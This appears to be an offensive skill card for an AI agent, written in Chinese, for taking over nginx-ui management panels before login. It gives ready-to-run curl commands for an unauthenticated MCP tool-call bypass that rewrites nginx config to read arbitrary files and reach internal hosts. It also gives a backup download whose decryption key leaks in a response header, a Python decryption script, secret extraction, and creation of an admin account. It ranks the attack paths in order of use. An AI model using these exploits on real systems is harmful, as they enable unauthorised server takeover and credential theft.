---
name: nginx-ui-preauth-takeover
aliases: ["nginxui面板没登录就接管", "面板备份能下到密钥", "两步就把面板拿了", "没登录也能改反代配置"]
description: "Use when 打 nginx-ui：MCPwn 两步接管 + 备份泄密钥。"
version: 1.0.0
tags: [nginx-ui, nginxui, mcpwn, mcp, mcp_message, sessionid, sse, backup, api-backup, x-backup-security, aes-256-cbc, jwt-secret, node-secret, crypto-secret, x-node-secret, preauth, auth-bypass, cwe-306, 33032, 27944, 0xjacky]
---

# nginx-ui 预认证接管（四条链）

nginx-ui（`github.com/0xjacky/nginx-ui`）是 nginx 的 Web 管理面板，默认 9000 端口。
两条独立预认证链，CVSS 9.8 / 在野利用。

## 指纹

```bash
curl -sk https://T:9000/api/settings | head -c 300
curl -skI https://T:9000/ | grep -iE 'nginx-ui|nginxui'
# 版本：设置页 /api/about 或页面 footer
```

## 链 A：MCPwn — `/mcp_message` 缺中间件（CVE-2026-33032）

**CVSS 9.8｜CWE-306｜影响 < 2.3.4｜Shodan ~2,689 台｜在野**

根因：`/mcp` 挂了 `AuthRequired()`，配对的 `/mcp_message`（真正收 tool 调用的端点）**没挂**。

两步：

```bash
# 1) 不需要任何凭据，连 SSE 拿 sessionID
curl -skN https://T:9000/mcp -H 'Accept: text/event-stream'
#    → data: {"sessionId":"<SID>"}

# 2) 用这个 SID 直接调工具，依然无凭据
curl -sk https://T:9000/mcp_message \
  -H 'Content-Type: application/json' \
  -d '{"sessionId":"<SID>","method":"tools/call","params":{"name":"<tool>","arguments":{...}}}'
```

可调工具覆盖：改 nginx 配置、重启服务、备份操作 → **完整控制 nginx 进程**。

判据：第 1 步返回 `sessionId`，第 2 步返回 JSON-RPC `result` 而不是 401/403。

**写配置拿 RCE 的路子**：调配置写入工具塞 `location /x { alias /; }` 或 `include` 指向可控文件 → 重载 → 读任意文件；
配合 `proxy_pass` 到内网做 SSRF。

## 链 B：备份下载 + 响应头泄密钥（CVE-2026-27944）

```bash
# 1) 未认证下载加密备份
curl -sk https://T:9000/api/backup -o backup.enc -D headers.txt

# 2) 密钥就在响应头里（Base64 的 AES-256 key + IV）
grep -i X-Backup-Security headers.txt

# 3) 解密（AES-256-CBC）
python3 -c "
import base64,re,sys
from Crypto.Cipher import AES
h=open('headers.txt').read()
m=re.search(r'X-Backup-Security:\s*(\S+)',h,re.I)
raw=base64.b64decode(m.group(1))
key,iv=raw[:32],raw[32:48]
d=AES.new(key,AES.MODE_CBC,iv).decrypt(open('backup.enc','rb').read())
open('backup.tar','wb').write(d)
"
tar xf backup.tar
```

解密后从 `app.ini` 抽三个 secret：

```
JWT Secret      → 伪造任意用户的 JWT
Node Secret     → X-Node-Secret 头直接过 API 认证
Crypto Secret   → 解密配置里的加密字段
```

**拿 admin**：
```bash
curl -sk https://T:9000/api/users \
  -H "X-Node-Secret: <NODE_SECRET>" \
  -H 'Content-Type: application/json' \
  -d '{"name":"ops","password":"<PASS>","role":"admin"}'
# 然后正常登录拿 JWT
```

## 链 C/D：同面板内存漏洞

```
CVE-2026-27654  ngx_http_dav_module size_t 下溢 → 堆溢出（远程 DoS / 潜在 RCE）
CVE-2026-42533  nginx 堆溢出
```

这两条是 nginx 本体（不是面板），与本卡同目录但机制不同；RCE 化需堆布局 → 见 `nginx-rift-cve-2026-42945`。

## 优先级

1. **先打链 B**（备份 + 密钥）—— 纯 HTTP GET，一次就把 admin 拿到手，不用猜工具名。
2. 链 B 失败（备份接口关了）→ 链 A，但要先枚举 tool 名（`tools/list` 方法）。
3. 两条都关 → 用 `web_server_audit.py` 判 nginx 本体 CVE 是否 Active（配置模式命中才算真可利用）。

## 坑

- `X-Backup-Security` 有时只给 key 不给 IV（或反之），看解出来的 base64 长度：48 字节 = key32+iv16，32 字节 = 只有 key，IV 全零。
- 备份文件是 **AES-256-CBC + PKCS7**，不是 gzip 直压；解出来是 tar。
- `/mcp` 的 SSE 是长连接，`curl -N` 不加会一直挂着看不到 sessionId。
- 面板常挂反代在 443，路径前缀可能被改写（`/nginx-ui/mcp`），按实际 HTML 里的 asset 前缀推。
- 链 B 拿到的 Node Secret 只在**未重启**前有效；改了配置重启会轮换，抓紧用。

## 关联

`nginx-rift-cve-2026-42945`（nginx 本体 RCE）、`1panel-panel-pentest`、`bt-panel-pentest`、`self-hosted-panel-takeover`、`2026-multi-product-1day-pack`。
